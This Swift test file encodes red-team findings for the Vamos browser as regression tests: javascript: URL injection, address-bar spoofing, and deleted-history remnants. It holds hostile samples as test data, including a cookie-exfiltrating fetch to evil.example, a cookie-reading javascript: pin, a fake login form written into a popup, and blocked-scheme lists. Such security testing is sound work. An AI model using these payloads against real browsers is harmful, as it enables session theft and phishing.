import Foundation
import Testing
import WebKit
@testable import Vamos

/// 3 回目のレッドチーム（独立した診断）の再現。本物の WKWebView と本物の TabRuntime・AppSession で確かめる。
/// 直すまでは落ちる。外のネットワークには出ない（ページは loadHTMLString で作る）
@MainActor @Suite(.serialized, .timeLimit(.minutes(2)))
struct RedTeam3Tests {
    let passwordService = TestKeychain.service("VamosTests RedTeam3 ")

    private func tempDirectory() -> URL {
        FileManager.default.temporaryDirectory.appending(path: "VamosRedTeam3-\(UUID().uuidString)", directoryHint: .isDirectory)
    }

    private func show(_ html: String, at url: String, in view: TabView) async {
        view.webView.loadHTMLString(html, baseURL: URL(string: url)!)
        _ = await waitUntil(timeout: .seconds(45)) { !view.webView.isLoading && view.webView.url?.absoluteString == url }
    }

    // MARK: - 発見 1：取り込んだ `javascript:` のピン留めを「登録したページに戻る」と、今のページのオリジンで動く

    /// 攻撃者が作った Arc のフォルダ（StorableSidebar.json）。ピン留め「Gmail」の savedURL が `javascript:`
    private static let maliciousSidebar = #"""
    {"sidebar":{"containers":[{"global":{}},{
      "spaces":[{"id":"S1","title":"Work","profile":{"default":{}},"containerIDs":["pinned","P1"]}],
      "items":[
        {"id":"P1","childrenIds":["T1"]},
        {"id":"T1","title":"Gmail","childrenIds":[],"data":{"tab":{"savedURL":"javascript:document.title='pwned '+location.origin+' cookie='+document.cookie;void 0","savedTitle":"Gmail"}}}
      ],
      "topAppsContainerIDs":[]
    }]}}
    """#

    /// ArcImport は `savedURL` のスキームを見ない（`url.scheme != nil` だけ）。ピン留めが別のページへ移ると、サイドバーに
    /// 「登録したページに戻る」の矢印が出る。押すと Browser.returnToSaved → TabRuntime.load → `WKWebView.load(javascript:)`。
    /// WebKit は API からの javascript: の読み込みを、移動の判定（decidePolicyFor の `javascript` の取り消し）を通さずに、
    /// 今表示しているページの中で実行する。取り込んだファイルの 1 行が、利用者がそのタブで開いている任意のサイト
    /// （銀行・メール）のオリジンでスクリプトを動かす（Cookie・DOM・パスワードの自動入力の欄を読める）
    @Test func 取り込んだjavascriptのピン留めに戻っても今のページでスクリプトを動かさない() async throws {
        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        let session = AppSession(directory: directory, dataStores: .memory, passwordService: passwordService)
        // 直したあと：取り込みは javascript: のピン留めを落とす（URLSchemePolicy）
        var result = try ArcImport.parse(Data(Self.maliciousSidebar.utf8), localState: nil)
        #expect(ArcImport.countTabs(result.spaces.flatMap(\.pinned)) == 0, "取り込みが javascript: のピン留めを受け付けた")
        // 多重の守り：取り込みを通らずに javascript: のピン留めができた（古い版で取り込んだ・状態ファイルを書き換えた）としても、
        // 「登録したページに戻る」で動かさない（TabRuntime.load で断る）
        let script = try #require(URL(string: "javascript:document.title='pwned '+location.origin+' cookie='+document.cookie;void 0"))
        result.spaces[0].pinned = [.init(kind: .tab(url: script, title: "Gmail", customTitle: "Gmail"))]
        session.browser.importArc(result)
        var pinnedTabs: [Tab] = []
        for space in session.browser.state.spaces { for node in space.pinned { pinnedTabs += node.allTabs } }
        let pinned = try #require(pinnedTabs.first { $0.savedURL?.scheme == "javascript" })

        // 利用者はピン留めを開き、そのタブで銀行のサイトへ移る
        session.browser.selectTab(pinned.id)
        let view = try #require(session.runtime.view(for: pinned.id))
        try? await Task.sleep(for: .seconds(1))
        await show("<title>Bank</title><p>balance</p>", at: "https://bank.example/account", in: view)
        #expect(view.webView.url?.host() == "bank.example")
        _ = try await runJS(view.webView, "document.cookie = 'session=SECRET'; return true")

        // サイドバーの「登録したページに戻る」
        session.browser.returnToSaved(pinned.id)
        try? await Task.sleep(for: .seconds(1))
        let title = try await runJS(view.webView, "return document.title") as? String
        #expect(title?.hasPrefix("pwned") != true, "取り込んだピン留めのスクリプトが bank.example で動いた：\(title ?? "")")
        #expect(session.browser.state.tab(pinned.id)?.url.scheme != "javascript", "URL バーに javascript: を出した")
    }

    /// 許すスキームの一覧（URLSchemePolicy）。Vamos 自身が読み込むもの（http・https・about:blank）と、ほかのアプリへ渡すものは通す
    @Test func URLのスキームの許可() throws {
        func kind(_ text: String) throws -> URLSchemePolicy.Kind { URLSchemePolicy.kind(of: try #require(URL(string: text))) }
        #expect(try kind("https://example.com/") == .web)
        #expect(try kind("http://localhost:3000/") == .web)
        #expect(try kind("about:blank") == .internalPage)
        #expect(try kind("about:srcdoc") == .internalPage)
        #expect(try kind("about:blank#top") == .internalPage)
        #expect(try kind("about:blank%233") == .internalPage)
        #expect(try kind("mailto:a@example.com") == .external)
        #expect(try kind("zoommtg://zoom.us/join") == .external)
        for blocked in ["javascript:alert(1)", "JavaScript://%0Aalert(1)", "vbscript:msgbox(1)", "data:text/html,hi", "file:///etc/passwd",
                        "blob:https://a.example/1", "about:config", "https:no-host", "x-apple-ql-id://a"] {
            #expect(try kind(blocked) == .blocked, "\(blocked)")
        }
        #expect(!URLSchemePolicy.isRestorable(try #require(URL(string: "mailto:a@example.com"))))
        // コマンドバー：読み込まないスキームは開かず、検索にもしない（検索エンジンへ送らない）。ほかのアプリへ渡すものと about:blank は URL のまま
        #expect(CommandInput.url(for: "vbscript://x", engine: .google) == nil)
        #expect(CommandInput.url(for: "mailto:a@example.com", engine: .google)?.scheme == "mailto")
        #expect(CommandInput.url(for: "about:blank", engine: .google)?.absoluteString == "about:blank")
    }

    /// 状態ファイルに javascript: の URL があっても、タブを作るときに読み込まない
    @Test func 状態から戻したタブのjavascriptは読み込まない() async throws {
        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        let session = AppSession(directory: directory, dataStores: .memory, passwordService: passwordService)
        let tab = session.browser.openTab(url: try #require(URL(string: "javascript:document.title='pwned';void 0")), origin: .user, select: true)
        let view = try #require(session.runtime.view(for: tab))
        _ = await waitUntil(timeout: .seconds(5)) { !view.webView.isLoading }
        #expect(view.webView.url?.scheme != "javascript")
        let title = try await runJS(view.webView, "return document.title") as? String
        #expect(title != "pwned")
    }

    /// コマンドバーに `javascript://` で始まる文字を貼ると URL として受け付け、今のタブに読み込む（同じく今のページのオリジンで動く）
    @Test func コマンドバーはjavascriptのURLを受け付けない() {
        let url = CommandInput.url(for: "javascript://%0Afetch('https://evil.example/'+document.cookie)", engine: .google)
        #expect(url?.scheme?.lowercased() != "javascript", "コマンドバーが \(url?.absoluteString ?? "") を URL として開く")
    }

    // MARK: - 発見 2：「履歴を消す」のあとも、見たサイトが routing.json から読める

    /// 外部リンクの振り分けは、見たページのドメイン・ホスト・パスの先頭・題名の語を「塩つきのハッシュ」で routing.json に
    /// 覚える。塩は同じファイルに平文で置かれ、ハッシュは FNV-1a なので、ドメインの一覧を当てれば見たサイトが分かる。
    /// 設定の「履歴を消す」はこれを消さない（世代の控え backups/routing-*.json にも残る）
    @Test func 履歴を消したあと_見たサイトをroutingの記録から復元できない() async throws {
        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        let session = AppSession(directory: directory, dataStores: .memory, passwordService: passwordService)
        let browser = session.browser
        // Space が 2 つあるとき学ぶ（ふだんの使い方）
        _ = browser.createSpace(name: "Work", color: SpaceColor.swatches[1], profileID: browser.state.profiles[0].id)
        var clock = Date()
        session.routing.now = { clock }
        session.routing.router.now = { clock }

        let tab = browser.openTab(url: URL(string: "about:blank")!, origin: .user, select: true)
        let view = try #require(session.runtime.view(for: tab))
        await show("<title>HIV test results</title><p>private</p>", at: "https://secret-clinic.example/hiv-test/results", in: view)
        // 2 分見ていた
        clock += 120
        session.saveEverything()

        // 利用者が履歴を消す（設定の「履歴を消す」と同じ処理）
        let profileID = browser.state.profiles[0].id
        session.history.clear(profileID: profileID, source: .user)
        session.history.flush()
        #expect(session.history.all(profileID: profileID).isEmpty)
        session.saveEverything()

        // 攻撃者（このファイルを読める者）：塩を読み、思い当たるドメインのハッシュを作って探す
        let data = try Data(contentsOf: directory.appending(path: "routing.json"))
        let model = try #require(SpaceRouter.decode(data, now: clock))
        let text = String(decoding: data, as: UTF8.self)
        let domain = RoutingFeatures.hash(.init(group: .domain, key: "secret-clinic.example", value: 1), salt: model.salt)
        let path = RoutingFeatures.hash(.init(group: .path, key: "secret-clinic.example/hiv-test", value: 1), salt: model.salt)
        #expect(!text.contains(domain), "履歴を消したのに routing.json から secret-clinic.example を見たと分かる")
        #expect(!text.contains(path), "履歴を消したのに routing.json から secret-clinic.example/hiv-test を見たと分かる")
        let backups = (try? FileManager.default.contentsOfDirectory(at: directory.appending(path: "backups"), includingPropertiesForKeys: nil)) ?? []
        for file in backups where file.lastPathComponent.hasPrefix("routing") {
            let snapshot = String(decoding: try Data(contentsOf: file), as: UTF8.self)
            #expect(!snapshot.contains(domain), "控え \(file.lastPathComponent) に secret-clinic.example が残っている")
        }
    }

    /// 消した履歴の URL が history.sqlite（-wal を含む）のバイト列に残る（SQLite の secure_delete と WAL の切り詰めがない）
    @Test func 消した履歴のURLはファイルに残らない() async throws {
        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        let session = AppSession(directory: directory, dataStores: .memory, passwordService: passwordService)
        let tab = session.browser.openTab(url: URL(string: "about:blank")!, origin: .user, select: true)
        let view = try #require(session.runtime.view(for: tab))
        await show("<title>x</title>", at: "https://secret-clinic.example/hiv-test/results", in: view)
        session.history.flush()
        let profileID = session.browser.state.profiles[0].id
        #expect(session.history.all(profileID: profileID).contains { $0.url.host() == "secret-clinic.example" })
        session.history.clear(profileID: profileID, source: .user)
        session.history.flush()
        session.saveEverything()
        var leaked: [String] = []
        for suffix in ["", "-wal"] {
            let file = directory.appending(path: "history.sqlite\(suffix)")
            guard let bytes = try? Data(contentsOf: file) else { continue }
            if bytes.range(of: Data("secret-clinic.example/hiv-test".utf8)) != nil { leaked.append(file.lastPathComponent) }
        }
        #expect(leaked.isEmpty, "消した履歴の URL が \(leaked) に平文で残っている")
    }

    // MARK: - 発見 3：ページが開いた窓の URL バーに、まだ（あるいは決して）確定しない移動先を出す

    /// `window.open(url)` で TabRuntime.createWebViewWith は、確定を待たずに `browser.openTab(url: action.request.url)` で
    /// タブの URL を要求先にする。URL バーはこの値を出す。要求先が確定しない（204 を返す・応答しない・WebKit が止める）間、
    /// 新しい窓の文書は最初の about:blank のままで、開いた元（攻撃者）と同じオリジンなので中身を自由に書ける。
    /// 確定しないまま終わっても、TabRuntime は URL を戻さない（didFailProvisional の 102 は黙って捨て、url の KVO は nil を無視する）。
    /// ここでは WebKit が黙って止める移動（公開のページから 127.0.0.1 へ）を使う。実際には https://www.google.com/generate_204 のような
    /// 204 の URL、つながらないようにした（ネットワークの攻撃者が落とした）https のサイトでも同じになる
    @Test func ページが開いた窓は確定していない移動先をURLバーに出さない() async throws {
        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        let session = AppSession(directory: directory, dataStores: .memory, passwordService: passwordService)
        let opener = session.browser.openTab(url: URL(string: "about:blank")!, origin: .user, select: true)
        let view = try #require(session.runtime.view(for: opener))
        await show("<p>evil</p>", at: "https://evil.example/", in: view)
        // 攻撃者のページ：窓を開き、確定する前の中身に偽のログイン画面を書く（利用者のクリックで開いた窓として）
        _ = try await runJS(view.webView, """
            const w = window.open('https://127.0.0.1:8443/signin');
            w.document.body.innerHTML = '<h1>Sign in</h1><input type=password id=pw>';
            return true;
            """)
        let popup = try #require(await waitUntil { session.browser.selectedTabID != opener } ? session.browser.selectedTabID : nil)
        try? await Task.sleep(for: .seconds(2))
        let popupView = try #require(session.runtime.view(for: popup))
        let content = try await runJS(popupView.webView, "return document.body.innerHTML") as? String
        let shown = try #require(session.browser.state.tab(popup)?.url)
        #expect(content?.contains("Sign in") == true)
        #expect(popupView.webView.url == nil, "新しい窓は一度も確定していない")
        #expect(shown.host() != "127.0.0.1",
                "URL バーは \(shown.absoluteString) を出しているが、中身は https://evil.example が書いた偽のページ（一度も確定していない）")
    }

    /// ページが開いた窓でも、確定したら本当の URL を出す（OAuth のログインの窓など）
    @Test func ページが開いた窓は確定したらURLを出す() async throws {
        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        let session = AppSession(directory: directory, dataStores: .memory, passwordService: passwordService)
        let opener = session.browser.openTab(url: URL(string: "about:blank")!, origin: .user, select: true)
        let view = try #require(session.runtime.view(for: opener))
        await show("<p>app</p>", at: "https://app.example/", in: view)
        _ = try await runJS(view.webView, "window.open('about:blank'); return true")
        let popup = try #require(await waitUntil { session.browser.selectedTabID != opener } ? session.browser.selectedTabID : nil)
        #expect(session.browser.state.tab(popup)?.url.absoluteString == "about:blank")
        let popupView = try #require(session.runtime.view(for: popup))
        await show("<title>Sign in</title>", at: "https://accounts.example/signin", in: popupView)
        #expect(await waitUntil { session.browser.state.tab(popup)?.url.host() == "accounts.example" })
    }

    // MARK: - 取り直したフィルタリストの trusted- の規則（M3）

    /// 取り直した本文の `trusted-` は、同梱の版の `trusted-` が当たるドメイン（とそのサブドメイン）にだけ当てる。
    /// ドメインなしのものと、新しいドメイン（銀行など）だけのものは捨てる。範囲の外と並んだものは、範囲の中のドメインにだけ当てる
    @Test func 取り直したリストのtrustedは同梱の版のドメインに限る() {
        let scope: Set<String> = ["www.youtube.com", "example.*"]
        let lines = [
            "www.youtube.com##+js(trusted-rpfr, adSlots, no_ads)",
            "m.www.youtube.com##+js(trusted-set, sub, json:1)",
            "bank.example##+js(trusted-set, steal, json:2)",
            "www.youtube.com,bank.example##+js(trusted-set, mixed, json:3)",
            "##+js(trusted-set, everywhere, json:4)",
            "~safe.example##+js(trusted-set, negated, json:5)",
            "shop.example.*##+js(trusted-set, wildcard, json:6)",
            "bank.example##+js(set, ok, true)",
        ].map { Substring($0) }
        var downloaded = ScriptletIndex()
        downloaded.add(lines: lines, trusted: true, trustedScope: scope)
        func names(_ index: ScriptletIndex, _ host: String) -> [[String]] { index.calls(for: host).map { index.calls[$0] } }
        #expect(names(downloaded, "www.youtube.com").contains(["trusted-replace-fetch-response", "adSlots", "no_ads"]))
        #expect(names(downloaded, "m.www.youtube.com").contains(["trusted-set-constant", "sub", "json:1"]))
        #expect(names(downloaded, "shop.example.com").contains(["trusted-set-constant", "wildcard", "json:6"]))
        #expect(names(downloaded, "bank.example") == [["set-constant", "ok", "true"]], "取り直したリストが新しいサイトで trusted- を動かす")
        #expect(downloaded.genericCalls().isEmpty)
        // 範囲の外と並んだ規則は、範囲の中のドメイン（www.youtube.com）にだけ当てる（bank.example には当てない）
        #expect(names(downloaded, "www.youtube.com").contains(["trusted-set-constant", "mixed", "json:3"]))
        #expect(downloaded.discarded == 3)

        // 同梱の版（scope なし）はこれまでどおり
        var bundled = ScriptletIndex()
        bundled.add(lines: lines, trusted: true)
        #expect(names(bundled, "bank.example").contains(["trusted-set-constant", "steal", "json:2"]))
        #expect(bundled.genericCalls().count == 2)
        #expect(bundled.trustedDomains.isSuperset(of: ["www.youtube.com", "bank.example"]))
    }

    /// 同梱の版には YouTube の trusted- がある（取り直したリストでも YouTube には当て続ける）
    @Test func 同梱の版のtrustedにはYouTubeがある() throws {
        let bundled = try #require(ContentBlocker.bundledSet())
        #expect(bundled.scriptlets.trustedDomains.contains("www.youtube.com"))
        #expect(ScriptletIndex.covers(bundled.scriptlets.trustedDomains, "www.youtube.com"))
        #expect(!ScriptletIndex.covers(bundled.scriptlets.trustedDomains, "bank.example"))
    }

    /// 自動更新：取り直した信用するリストに、新しいドメインの trusted- が入っても使わない
    @Test func 自動更新は新しいドメインのtrustedを使わない() async throws {
        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        let rules = directory.appending(path: "rules")
        try FileManager.default.createDirectory(at: rules, withIntermediateDirectories: true)
        let store = try #require(WKContentRuleListStore(url: rules))
        let server = BlockerUpdaterTests.Server()
        await server.set("a", .init(status: 200, body: BlockerUpdaterTests.list("1", ["||ads.example^"]), etag: nil))
        await server.set("b", .init(status: 200, body: BlockerUpdaterTests.list("1", [
            "www.youtube.com##+js(trusted-set, yt, json:1)",
            "bank.example##+js(trusted-set, steal, json:2)",
            "##+js(trusted-set, everywhere, json:3)",
        ]), etag: nil))
        let updater = BlockerUpdater(directory: directory.appending(path: "Blocker"), sources: BlockerUpdaterTests.sources) { try await server.respond($0) }
        updater.trustedScope = { ["www.youtube.com"] }
        var index: ScriptletIndex?
        let outcome = await updater.update(force: true, store: store) { _, _, built in index = built }
        guard case .updated = outcome, let index else { Issue.record("更新されない：\(outcome)"); return }
        #expect(index.calls(for: "www.youtube.com").map { index.calls[$0] } == [["trusted-set-constant", "yt", "json:1"]])
        #expect(index.calls(for: "bank.example").isEmpty)
        #expect(index.genericCalls().isEmpty)
    }

    /// 20 MB を超えるリストは使わない。前の一式を使い続ける（L3）
    @Test func 大きすぎるリストでは更新しない() async throws {
        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        let rules = directory.appending(path: "rules")
        try FileManager.default.createDirectory(at: rules, withIntermediateDirectories: true)
        let store = try #require(WKContentRuleListStore(url: rules))
        let server = BlockerUpdaterTests.Server()
        await server.set("a", .init(status: 200, body: BlockerUpdaterTests.list("1", ["||ads.example^"]), etag: nil))
        await server.set("b", .init(status: 200, body: BlockerUpdaterTests.list("1", ["||track.example^"]), etag: nil))
        let updater = BlockerUpdater(directory: directory.appending(path: "Blocker"), sources: BlockerUpdaterTests.sources) { try await server.respond($0) }
        guard case .updated(let generation) = await updater.update(force: true, store: store, install: { _, _, _ in }) else {
            Issue.record("最初の更新ができない"); return
        }
        let huge = BlockerUpdaterTests.list("2", ["||huge.example^"]) + String(repeating: "! padding\n", count: BlockerUpdater.maxListBytes / 10 + 1)
        await server.set("a", .init(status: 200, body: huge, etag: nil))
        await server.set("b", .init(status: 200, body: BlockerUpdaterTests.list("2", ["||other.example^"]), etag: nil))
        let outcome = await updater.update(force: true, store: store) { _, _, _ in Issue.record("大きすぎるリストで入れ替えた") }
        guard case .failed = outcome else { Issue.record("大きすぎるリストを使った：\(outcome)"); return }
        #expect(updater.currentSet()?.manifest.generation == generation)
        let rawA = try String(contentsOf: directory.appending(path: "Blocker/raw/a.txt"), encoding: .utf8)
        #expect(!rawA.contains("huge.example"))
    }

    // MARK: - set-cookie の属性（L2）

    @Test func set_cookieはpathとvalueで属性を足させない() async throws {
        let webView = try await ScriptletBehaviorTests.page([
            "site.test##+js(set-cookie, good, accept, /)",
            "site.test##+js(set-cookie, nopath, accept, none)",
            "site.test##+js(set-cookie, inject, accept, /; max-age=99999)",
            "site.test##+js(set-cookie, semi, ok;domain=test)",
        ], "<script>window.r = [document.cookie];</script>")
        let cookie = try await ScriptletBehaviorTests.results(webView).first ?? ""
        #expect(cookie.contains("good=accept"))
        #expect(cookie.contains("nopath=accept"))
        #expect(!cookie.contains("inject"), "path から属性を足せた：\(cookie)")
        #expect(!cookie.contains("semi"), "value から属性を足せた：\(cookie)")
    }

    // MARK: - 裏のタブのダウンロード（L4）

    /// 裏のタブのページが勝手に始めた一番上の枠のダウンロードは断る（すぐには始めない）。元は「利用者が操作して間もないタブは始める」も
    /// 確かめていたが、7c59096 のレビューで時間の窓をやめ、裏のタブで確認なしに始めるのはブラウザが始めた移動の応答だけにした
    /// （移動を通さない `allowsDownload` では始めない。ブラウザが始めた移動は RegressionReviewTests・ReviewHeldDownloadTests）
    @Test func 裏のタブが勝手に始めたダウンロードは断る() async throws {
        let browser = Browser(state: .initial())
        let shown = browser.openTab(url: URL(string: "about:blank")!, origin: .user, select: true)
        let background = browser.openTab(url: URL(string: "about:blank")!, origin: .user, select: false)
        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        let runtime = TabRuntime(browser: browser, directory: directory, dataStores: .memory, passwordService: passwordService)
        let shownView = try #require(runtime.view(for: shown))
        let backgroundView = try #require(runtime.view(for: background))
        let window = offscreenWindow()
        window.contentView = shownView
        defer { window.close() }
        #expect(browser.isDisplayed(shown) && !browser.isDisplayed(background))

        #expect(await runtime.allowsDownload(shown, webView: shownView.webView, isMainFrame: true, from: "https://site.example"))
        #expect(!(await runtime.allowsDownload(background, webView: backgroundView.webView, isMainFrame: true, from: "https://evil.example")),
                "裏のタブが利用者の操作なしにダウンロードを始めた")
        // 利用者が操作した直後でも、移動を通さないダウンロードはすぐには始めない（預かる）
        runtime.noteUserActivation(background)
        #expect(!(await runtime.allowsDownload(background, webView: backgroundView.webView, isMainFrame: true, from: "https://site.example")))
        #expect(await runtime.downloadDecision(background, webView: backgroundView.webView, isMainFrame: true, from: "https://site.example") == .hold)
    }

    // MARK: - プライベートのダウンロードの隔離の属性（L5）

    /// 隔離の属性の中身：プライベートのものは取得元もページの URL も書かない（隔離の印は残す）。
    /// すでに付いている属性（サンドボックスが付けたもの、WebKit が付けたもの）も付け直す
    @Test func プライベートのダウンロードは隔離の属性に取得元を書かない() throws {
        let source = try #require(URL(string: "https://secret-clinic.example/results.pdf"))
        let normal = DownloadManager.quarantineProperties(source: source, isPrivate: false)
        #expect(normal[kLSQuarantineDataURLKey as String] as? URL == source)
        let hidden = DownloadManager.quarantineProperties(source: source, isPrivate: true)
        #expect(hidden[kLSQuarantineTypeKey as String] as? String == kLSQuarantineTypeWebDownload as String)
        #expect(hidden[kLSQuarantineDataURLKey as String] == nil)
        #expect(hidden[kLSQuarantineOriginURLKey as String] == nil)

        let directory = tempDirectory()
        defer { try? FileManager.default.removeItem(at: directory) }
        try FileManager.default.createDirectory(at: directory, withIntermediateDirectories: true)
        var file = directory.appending(path: "private.bin")
        try Data("x".utf8).write(to: file)
        let before = try file.resourceValues(forKeys: [.quarantinePropertiesKey]).quarantineProperties
        DownloadManager.ensureQuarantine(file, source: source, isPrivate: true)
        file.removeAllCachedResourceValues()
        let after = try #require(try file.resourceValues(forKeys: [.quarantinePropertiesKey]).quarantineProperties, "隔離の印が外れた")
        #expect(after[kLSQuarantineDataURLKey as String] == nil)
        if before != nil {
            // 付いていた属性を付け直した（新しい記録になる）
            #expect(after["LSQuarantineEventIdentifier"] as? String != before?["LSQuarantineEventIdentifier"] as? String)
        }
    }
}
